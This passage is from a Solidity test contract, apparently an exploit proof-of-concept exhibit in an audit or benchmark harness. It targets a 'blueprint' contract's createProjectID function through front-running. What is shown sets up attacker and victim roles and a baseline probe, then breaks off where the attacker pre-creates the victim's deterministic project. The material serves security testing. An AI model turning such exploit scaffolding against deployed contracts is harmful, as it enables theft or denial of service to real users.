// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_190_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address user1 = vm.addr(0x1111);
        address victim = vm.addr(0x2222);
        address attacker = vm.addr(0xA11CE);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Probe 1: a legitimate user creates a project normally
        vm.prank(user1);
        bool okBefore = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeWithSelector(blueprint.createProjectID.selector)
        );
        assertTrue(okBefore, "probe before should succeed");

        // Attack: attacker pre-creates the victim's deterministic project